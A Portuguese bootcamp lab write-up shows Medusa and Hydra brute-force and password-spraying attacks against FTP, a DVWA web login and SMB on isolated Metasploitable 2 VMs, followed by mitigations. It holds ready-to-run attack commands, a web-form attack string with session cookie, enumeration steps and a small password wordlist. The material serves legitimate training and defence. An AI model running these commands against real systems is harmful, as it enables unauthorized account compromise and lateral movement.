# Ataques de Força Bruta em Ambiente Controlado — Kali Linux + Medusa

Laboratório prático de auditoria de credenciais contra ambientes deliberadamente
vulneráveis (DVWA e Metasploitable 2), cobrindo força bruta em FTP, formulário web
e *password spraying* em SMB, com as respectivas medidas de mitigação.

> **Desafio DIO — Formação/Bootcamp de Cyber Security.** Documentação de estudo.

---

## Sumário

- [1. Resumo executivo](#1-resumo-executivo)
- [2. Objetivos](#2-objetivos)
- [3. Escopo, autorização e ética](#3-escopo-autorização-e-ética)
- [4. Arquitetura do laboratório](#4-arquitetura-do-laboratório)
- [5. Preparação do ambiente](#5-preparação-do-ambiente)
- [6. Metodologia](#6-metodologia)
- [7. Reconhecimento e enumeração](#7-reconhecimento-e-enumeração)
- [8. Cenário A — Força bruta em FTP](#8-cenário-a--força-bruta-em-ftp)
- [9. Cenário B — Força bruta em formulário web (DVWA)](#9-cenário-b--força-bruta-em-formulário-web-dvwa)
- [10. Cenário C — Password spraying em SMB](#10-cenário-c--password-spraying-em-smb)
- [11. Comparação Medusa vs. Hydra](#11-comparação-medusa-vs-hydra)
- [12. Wordlists](#12-wordlists)
- [13. Análise de resultados](#13-análise-de-resultados)
- [14. Mitigações e recomendações](#14-mitigações-e-recomendações)
- [15. Lições aprendidas](#15-lições-aprendidas)
- [16. Estrutura do repositório](#16-estrutura-do-repositório)
- [17. Referências](#17-referências)

---

## 1. Resumo executivo

Este projeto documenta a execução, em ambiente de laboratório isolado, de ataques de
força bruta contra três serviços distintos (FTP, HTTP e SMB), usando o **Medusa** e o
**THC-Hydra** a partir de uma estação **Kali Linux**. O objetivo não é "invadir", e sim
entender como credenciais fracas são exploradas na prática e, principalmente, como
preveni-las.

Para cada cenário são registrados: o comando utilizado, a wordlist empregada, a
validação do acesso obtido e a recomendação de mitigação correspondente. Todo o tráfego
ocorreu em uma rede **host-only**, sem qualquer exposição a redes externas.

**Principal conclusão:** em todos os cenários, o fator determinante do sucesso do ataque
foi a existência de credenciais fracas ou padrão combinada com a ausência de bloqueio de
tentativas. Nenhuma das técnicas aqui demonstradas funciona de forma relevante quando
MFA, política de senhas e *account lockout* estão aplicados.

---

## 2. Objetivos

- Compreender o funcionamento de ataques de força bruta em diferentes serviços (FTP, Web, SMB).
- Operar o Kali Linux, o Medusa e o Hydra para auditoria de senhas em ambiente controlado.
- Comparar duas ferramentas distintas executando a mesma tarefa.
- Produzir documentação técnica clara, estruturada e reproduzível.
- Reconhecer vulnerabilidades de credenciais e propor mitigações mapeadas a boas práticas.
- Usar o GitHub como portfólio técnico.

---

## 3. Escopo, autorização e ética

Toda a atividade descrita foi realizada **exclusivamente** em máquinas virtuais de minha
propriedade, montadas para fins educacionais, em rede isolada sem acesso à internet ou a
terceiros. Os alvos (DVWA e Metasploitable 2) são aplicações **propositalmente
vulneráveis**, distribuídas justamente para treino de segurança.

| Item | Definição |
|------|-----------|
| Tipo de teste | Caixa-branca, em laboratório próprio |
| Alvos autorizados | VMs locais DVWA e Metasploitable 2 |
| Rede | Host-only / interna, sem roteamento externo |
| Janela de testes | 27/11/2026 (laboratório local) |
| Fora de escopo | Qualquer host, serviço ou rede que não as VMs acima |

> **Aviso.** Executar estas técnicas contra sistemas sem autorização formal e por escrito
> é crime (no Brasil, enquadrável no art. 154-A do Código Penal). O valor profissional da
> força bruta está na auditoria autorizada e na defesa — não no ataque.

---

## 4. Arquitetura do laboratório

![Topologia do laboratório — rede host-only isolada com Kali e Metasploitable 2](imagens/00-topologia.png)

| VM | Papel | SO | IP |
|----|-------|----|-----|
| Kali Linux | Estação de ataque/auditoria | Kali Rolling | 192.168.41.128 |
| Metasploitable 2 | Alvo: FTP, SMB e DVWA (web, em `/dvwa/`) | Linux | 192.168.41.129 |

> **Nota de ambiente.** Host Windows 11, hypervisor **VMware Workstation Pro**. O DVWA não
> é uma VM separada: ele já vem dentro do Metasploitable 2, acessível em
> `http://192.168.41.129/dvwa/`. Logo, o laboratório são **duas** VMs (Kali e
> Metasploitable). Confirme que ambas estão em rede **host-only** (não NAT nem bridge),
> para que nada saia para a internet.

---

## 5. Preparação do ambiente

1. Criar a rede host-only no hypervisor e conectar as três VMs apenas nela.
2. Subir as VMs e confirmar conectividade a partir do Kali:

   ```bash
   ip a                          # descobrir o IP do próprio Kali
   ping -c 2 192.168.41.129      # Metasploitable 2 (hospeda FTP, SMB e DVWA)
   ```

3. No DVWA, ajustar o nível de segurança conforme o cenário (iniciar em **Low**):
   `DVWA Security > Security Level > Low`.
4. Confirmar que as ferramentas estão instaladas (ambas já vêm no Kali):

   ```bash
   medusa -V ; medusa -d       # Medusa: versão e módulos (ftp, http, smbnt, web-form, ...)
   hydra -h                    # Hydra: ajuda e protocolos suportados
   ```

> Capturas desta etapa: `imagens/00-topologia.png`, `imagens/01-conectividade.png`.

---

## 6. Metodologia

As execuções seguem, de forma simplificada, as fases de um teste de intrusão
(referência: **PTES** e **OWASP Testing Guide**):

1. **Reconhecimento/enumeração** — descobrir serviços, versões e, quando possível, usuários.
2. **Preparação** — montar wordlists coerentes com o alvo.
3. **Exploração de credenciais** — executar Medusa e Hydra por serviço.
4. **Validação** — confirmar manualmente o acesso obtido.
5. **Mitigação** — registrar o que impediria o ataque.

Cada cenário abaixo é apresentado com: contexto, comando, parâmetros explicados, evidência
esperada e mitigação. A ferramenta principal de cada serviço é indicada no cenário; a
seção 11 consolida a comparação entre as duas.

---

## 7. Reconhecimento e enumeração

Mapeamento de portas e serviços do alvo com **Nmap** antes de qualquer ataque:

```bash
# Varredura de serviços e versões
nmap -sV -p 21,139,445,80 192.168.41.129 -oN imagens/02-nmap-metasploitable.txt

# Enumeração de usuários/compartilhamentos SMB (útil para o Cenário C)
enum4linux -a 192.168.41.129 | tee imagens/03-enum4linux.txt
```

Parâmetros:

- `-sV` — detecta a versão do serviço (ajuda a escolher o módulo e a wordlist certos).
- `-p` — restringe às portas de interesse (21 FTP, 139/445 SMB, 80 HTTP).
- `-oN` — salva a saída como evidência.

### 7.1 Resultado da varredura

A varredura confirmou os três serviços-alvo ativos no `192.168.41.129`:

| Porta | Serviço | Versão | Usado no cenário |
|-------|---------|--------|------------------|
| 21/tcp | FTP | vsftpd 2.3.4 | A — força bruta em FTP |
| 80/tcp | HTTP | Apache httpd 2.2.8 (hospeda o DVWA) | B — brute force web |
| 139, 445/tcp | SMB | Samba smbd 3.x–4.x (workgroup WORKGROUP) | C — password spraying |

Leitura: o endereço MAC iniciado em `00:0C:29` (VMware) e a latência abaixo de 1 ms
confirmam que o alvo é a VM local, em rede isolada — nenhum tráfego sai para a internet.
As versões expostas são antigas de propósito (o Metasploitable 2 é um alvo de treino); a
`vsftpd 2.3.4`, por exemplo, é uma versão historicamente vulnerável. Para este desafio o
foco é a autenticação por credenciais, mas mapear versões é o que, num trabalho real,
direcionaria os próximos passos.

### 7.2 Enumeração de usuários via SMB

O `enum4linux` revelou uma falha de configuração relevante: o servidor **aceita sessão
anônima** (usuário e senha vazios — "null session"). Isso permitiu listar todos os
usuários locais da máquina **sem autenticação** — entre eles `msfadmin`, `user`,
`service`, `postgres`, `root` e diversas contas de serviço. Essa lista alimenta o password
spraying do Cenário C.

> Achado: sessão nula (null session) habilitada no SMB — tratado nas mitigações (seção 14).

> Evidência: `imagens/02-nmap-metasploitable.txt`, `imagens/03-enum4linux.txt`.

---

## 8. Cenário A — Força bruta em FTP

**Contexto.** O Metasploitable 2 expõe um FTP com credenciais fracas. Objetivo: descobrir
uma combinação usuário/senha válida. Este cenário é executado com **as duas ferramentas**
para servir de base à comparação da seção 11.

Medusa:

```bash
medusa -h 192.168.41.129 \
       -u msfadmin \
       -P wordlists/passwords.txt \
       -M ftp \
       -t 4 -f -v 6 | tee imagens/10-medusa-ftp.txt
```

Hydra (mesmos usuário, senha e alvo):

```bash
hydra -l msfadmin -P wordlists/passwords.txt ftp://192.168.41.129 \
      -t 4 -f -V | tee imagens/12-hydra-ftp.txt
```

Parâmetros (Medusa):

| Flag | Significado |
|------|-------------|
| `-h` | Host alvo |
| `-u` | Usuário único (use `-U wordlists/users.txt` para lista de usuários) |
| `-P` | Arquivo de senhas (use `-p 'senha'` para uma única senha) |
| `-M ftp` | Módulo do serviço |
| `-t 4` | Threads paralelas (mantenha baixo no lab para não derrubar o serviço) |
| `-f` | Para no primeiro par válido encontrado |
| `-v 6` | Nível de verbosidade |

**Validação do acesso** (confirmar manualmente que a credencial funciona):

```bash
ftp 192.168.41.129
# usuário e senha encontrados -> listar diretório como prova
```

**Resultado (Medusa).** Credencial encontrada já na primeira tentativa:
`msfadmin : msfadmin`. O Medusa testou as senhas em paralelo (`-t 4`), por isso o log
ainda registra algumas verificações seguintes antes de encerrar: o `-f` interrompe o host
assim que o primeiro acerto é confirmado, mas as tentativas já disparadas no mesmo lote
continuam aparecendo no registro.

> Evidência: `imagens/10-medusa-ftp.txt`, `imagens/12-hydra-ftp.txt` (Hydra, para comparação),
> `imagens/11-ftp-login-ok.txt` (validação do login).

---

## 9. Cenário B — Força bruta em formulário web (DVWA)

**Contexto.** Automatizar tentativas de login no módulo *Brute Force* do DVWA (nível Low).
Formulários web exigem informar a URL, os campos do POST/GET e a mensagem que indica falha.
Aqui o **Hydra** é a ferramenta principal, por lidar melhor com HTTP e cookies.

Hydra (ferramenta principal para web):

```bash
hydra -l admin -P wordlists/passwords.txt 192.168.41.129 \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie\: PHPSESSID=<seu_phpsessid>; security=low:Username and/or password incorrect." \
  -V | tee imagens/21-hydra-dvwa.txt
```

A ordem dos campos segue o que o próprio `hydra -U http-get-form` documenta:
`<url>:<parâmetros>:<opcionais>:<condição>`. O cookie de sessão (`H=`) entra **antes** da
condição, e a mensagem de falha fica por **último**. O `PHPSESSID` é obtido nas ferramentas
de desenvolvedor do navegador (F12 > Storage > Cookies), com o DVWA em nível Low. Apenas o
dois-pontos interno de `Cookie:` é escapado (`Cookie\:`).

- `^USER^` / `^PASS^` — marcadores que o Hydra substitui pelos valores da wordlist.
- `Username and/or password incorrect.` — trecho que aparece **quando o login falha**.
- `H=Cookie\: ...` — envia a sessão autenticada do DVWA (o `PHPSESSID` capturado no navegador).

Medusa (módulo `web-form`, para comparação):

```bash
medusa -h 192.168.41.129 \
       -u admin \
       -P wordlists/passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"username=&password=&Login=Login" \
       -m DENY-SIGNAL:"incorrect" \
       -v 6 | tee imagens/21-medusa-dvwa.txt
```

> **Observação de Pleno.** O módulo web do Medusa é mais limitado que o do Hydra. Para
> formulários com token anti-CSRF (DVWA em *Medium/High*), nenhuma das duas resolve
> sozinha sem antes capturar o token — registre essa limitação no relatório, é o tipo de
> nuance que demonstra critério.

**Resultado (Hydra).** Credencial do DVWA encontrada: `admin : password`. O ataque
percorreu as 8 senhas e identificou a válida porque a página, em nível Low, não impõe
bloqueio de tentativas nem CAPTCHA.

**Nota técnica (calibração do Hydra).** A versão instalada (9.7) não aceitou o prefixo `F=`
como parâmetro opcional e exige a condição de falha como **campo final**; as primeiras
tentativas falharam por ordem de campos e por excesso de escape. A sintaxe correta foi
obtida consultando o help do módulo (`hydra -U http-get-form`) — lição registrada: confirmar
a sintaxe na própria ferramenta em vez de copiar um comando pronto.

> Evidência: `imagens/21-hydra-dvwa.txt` (ataque), `imagens/22-dvwa-acesso.png` (tela do DVWA).

---

## 10. Cenário C — Password spraying em SMB

**Contexto.** Diferente da força bruta clássica (muitas senhas contra um usuário), o
*password spraying* testa **uma senha provável contra vários usuários**, reduzindo o risco
de bloqueio de conta. Usa-se a lista de usuários enumerada na fase 7.

Medusa:

```bash
medusa -h 192.168.41.129 \
       -U wordlists/users.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 -v 6 | tee imagens/30-medusa-smb-spray.txt
```

Hydra (equivalente):

```bash
hydra -L wordlists/users.txt -p "msfadmin" smb://192.168.41.129 \
      -V | tee imagens/31-hydra-smb-spray.txt
```

- `-U` / `-L` — lista de usuários (saída do `enum4linux`).
- `-p` — **uma** senha, aplicada a todos os usuários (padrão do spraying).
- `-t 1` (Medusa) — serializa as tentativas, mais fiel ao comportamento furtivo do spraying.

**Validação:**

```bash
smbclient -L //192.168.41.129 -U <usuario_valido>
```

**Resultado (Medusa).** O spraying confirmou o **reuso de credencial**: a senha `msfadmin`,
quebrada no FTP (Cenário A), autenticou a conta `msfadmin` também no SMB, com acesso ao
compartilhamento administrativo (`SUCCESS (ADMIN$ - Access Allowed)`). As demais contas da
lista (`user`, `service`, `postgres`, `root`, `ftp`, `backup`) não aceitaram essa senha. O
servidor ainda respondeu "ENCRYPTED password without security signatures", indicando
ausência de assinatura SMB (SMB signing) — outra fraqueza de configuração registrada nas
mitigações.

> Evidência: `imagens/30-medusa-smb-spray.txt`, `imagens/32-smb-login.txt` (validação do acesso).

---

## 11. Comparação Medusa vs. Hydra

Ambas são ferramentas livres de força bruta de credenciais, já presentes no Kali. A
diferença está mais na sintaxe e no ajuste fino por protocolo do que no resultado final.
As tabelas abaixo servem tanto de referência de comandos quanto de registro dos seus testes.

### 11.1 Equivalência de parâmetros

| Função | Medusa | Hydra |
|--------|--------|-------|
| Host alvo | `-h <ip>` | último argumento (ou `servico://<ip>`) |
| Serviço/módulo | `-M ftp` / `-M smbnt` / `-M web-form` | prefixo do protocolo: `ftp://`, `smb://`, `http-get-form` |
| Usuário único | `-u <user>` | `-l <user>` |
| Lista de usuários | `-U <arquivo>` | `-L <arquivo>` |
| Senha única | `-p <senha>` | `-p <senha>` |
| Lista de senhas | `-P <arquivo>` | `-P <arquivo>` |
| Threads | `-t <n>` | `-t <n>` |
| Parar no 1º acerto | `-f` | `-f` |
| Verboso | `-v 6` | `-V` |

### 11.2 Comando equivalente por cenário

| Cenário | Medusa | Hydra |
|---------|--------|-------|
| FTP | `medusa -h IP -u msfadmin -P pass.txt -M ftp -t 4 -f` | `hydra -l msfadmin -P pass.txt ftp://IP -t 4 -f` |
| Web (DVWA) | `medusa -h IP -u admin -P pass.txt -M web-form -m FORM:... ` | `hydra -l admin -P pass.txt IP http-get-form "..."` |
| SMB (spray) | `medusa -h IP -U users.txt -p "senha" -M smbnt` | `hydra -L users.txt -p "senha" smb://IP` |

### 11.3 Registro de desempenho (preencher com a sua execução)

| Cenário | Serviço | Tempo Medusa | Tempo Hydra | Credencial obtida | Observação |
|---------|---------|--------------|-------------|-------------------|------------|
| A | FTP | <1s (pelo log) | 0,99s (`time`) | msfadmin:msfadmin | mesma wordlist (8 senhas) e `-t 4` |
| B | HTTP (DVWA) | — (não executado) | <1s | admin:password | calibração de sintaxe do Hydra |
| C | SMB | <1s (pelo log) | — (não executado) | msfadmin:msfadmin (ADMIN$) | spraying: 1 senha × 7 usuários |

> Para uma medição comparável, use **a mesma wordlist e o mesmo número de threads** nas
> duas ferramentas. Dá para cronometrar na raça colocando `time` antes do comando
> (ex.: `time hydra ...`) e anotar o campo `real` da saída.

### 11.4 Quando preferir cada uma

- **Medusa** — modular e estável em serviços de rede (FTP, SMB, SSH). Saída organizada.
- **Hydra** — mais forte em HTTP/formulários web e com leque maior de protocolos. Costuma
  ser a escolha padrão para o cenário web.

---

## 12. Wordlists

| Arquivo | Uso | Origem |
|---------|-----|--------|
| `wordlists/users.txt` | Usuários (Cenários A e C) | Enumeração `enum4linux` |
| `wordlists/passwords.txt` | Senhas (todos os cenários) | Lista própria + amostra do `rockyou` |

Exemplo de `wordlists/passwords.txt` (mantido curto de propósito para o lab):

```
password
123456
admin
msfadmin
root
toor
```

> O `rockyou.txt` completo está em `/usr/share/wordlists/rockyou.txt.gz` no Kali
> (descompacte com `gunzip`). Para o laboratório, uma wordlist pequena e coerente com o
> alvo é mais didática e mais rápida do que uma lista de milhões de linhas.

---

## 13. Análise de resultados

| Cenário | Serviço | Credencial obtida | Ferramenta mais rápida | Observação |
|---------|---------|-------------------|------------------------|------------|
| A | FTP | msfadmin:msfadmin | empate (ambas <1s) | credencial do sistema, reutilizável no SMB |
| B | HTTP (DVWA) | admin:password | Hydra (Medusa não executado) | sem bloqueio de tentativas no nível Low |
| C | SMB | msfadmin:msfadmin (acesso ADMIN$) | Medusa (Hydra não executado) | reuso de credencial do FTP confirmado |

Os três serviços cederam a ataques de credenciais, mas o fator decisivo foi sempre o
mesmo: senha fraca ou padrão combinada com a ausência de bloqueio de tentativas — não a
ferramenta. Medusa e Hydra encontraram as credenciais em tempos equivalentes (abaixo de
1 segundo no FTP), o que mostra que, com uma wordlist pequena e coerente com o alvo, a
velocidade do atacante deixa de ser o gargalo; o gargalo é a qualidade da senha.

O ponto mais ilustrativo foi o reuso de credencial entre FTP e SMB: a mesma `msfadmin`
quebrada no Cenário A autenticou a conta no Cenário C, com acesso ao compartilhamento
administrativo. Uma única senha fraca em um serviço abriu outro. Esse encadeamento foi
ainda facilitado pela sessão anônima (null session) do SMB, que entregou a lista completa
de usuários sem autenticação — sem ela, o password spraying não teria alvos. Já o DVWA
caiu porque o nível Low não impõe nenhuma contenção (bloqueio, atraso progressivo ou
CAPTCHA), permitindo testar todas as senhas em sequência sem resistência.

---

## 14. Mitigações e recomendações

Organizadas por serviço e, ao final, controles transversais.

**FTP**
- Substituir FTP por FTPS/SFTP (FTP trafega credenciais em texto claro).
- Desativar login anônimo e contas padrão.

**Aplicação web (DVWA e similares)**
- *Rate limiting* e CAPTCHA após N tentativas.
- Bloqueio temporário por usuário/IP (*account lockout*).
- Tokens anti-CSRF e mensagens de erro genéricas (não revelar se o usuário existe).

**SMB**
- Desativar SMBv1; aplicar política de senha forte.
- Bloqueio de conta e monitoramento de múltiplas falhas de autenticação.

**Controles transversais (os que mais importam)**
- **MFA** — anula, na prática, a força bruta de senha isolada.
- **Política de senhas** — comprimento mínimo, complexidade, proibição de senhas vazadas.
- **Account lockout / backoff progressivo** — limita tentativas por janela de tempo.
- **Detecção** — alertar em picos de falhas de login (SIEM, fail2ban).
- **Higiene de credenciais** — remover contas padrão e credenciais "chumbadas" em código.

> Mapeamento rápido: estes controles atendem a boas práticas do **CIS Controls v8**
> (Controle 5 — Gestão de Contas) e do **OWASP ASVS** (V2 — Autenticação).

---

## 15. Lições aprendidas

A lição central deste laboratório é que o elo mais fraco quase nunca é a ferramenta — é a
credencial. Em todos os três serviços, o que determinou o sucesso do ataque foi a senha
fraca ou reutilizada, não a sofisticação do Medusa ou do Hydra. Isso reposiciona a defesa:
MFA, política de senhas e bloqueio de tentativas valem mais do que qualquer tentativa de
esconder o serviço.

Documentar ao vivo se mostrou essencial. A calibração do Hydra no Cenário B — o erro com
`F=`, a ordem dos campos e o escape do cookie — só ficou registrada com precisão porque foi
anotada no momento; reconstruir isso no fim seria impossível. O hábito de consultar o help
da própria ferramenta (`hydra -U http-get-form`) em vez de copiar comandos prontos resolveu
o que tentativa e erro não resolviam.

Por fim, vi na prática o reuso de credencial que, na teoria, parece abstrato: a senha do
FTP valendo no SMB é exatamente o movimento lateral que um atacante real explora. Conectando
ao cenário atual, ferramentas automatizadas apenas aceleram esse encadeamento — a técnica de
base continua sendo a credencial fraca. Fortalecer credenciais e monitorar tentativas de
autenticação é o que efetivamente quebra a cadeia.

---

## 16. Estrutura do repositório

![Estrutura do repositório — pastas e arquivos do projeto](imagens/16-estrutura.png)

---

## 17. Referências

- Kali Linux — site oficial: https://www.kali.org/
- DVWA — Damn Vulnerable Web Application: https://github.com/digininja/DVWA
- Medusa — documentação/manual (`man medusa`)
- THC-Hydra — repositório oficial: https://github.com/vanhauser-thc/thc-hydra
- Nmap — manual oficial: https://nmap.org/book/man.html
- OWASP Testing Guide; CIS Controls v8; OWASP ASVS

---

> Documentação produzida para fins educacionais, em laboratório próprio e isolado.
> Autor: Rodrigo Matoso — [@rmatoso](https://github.com/rmatoso).
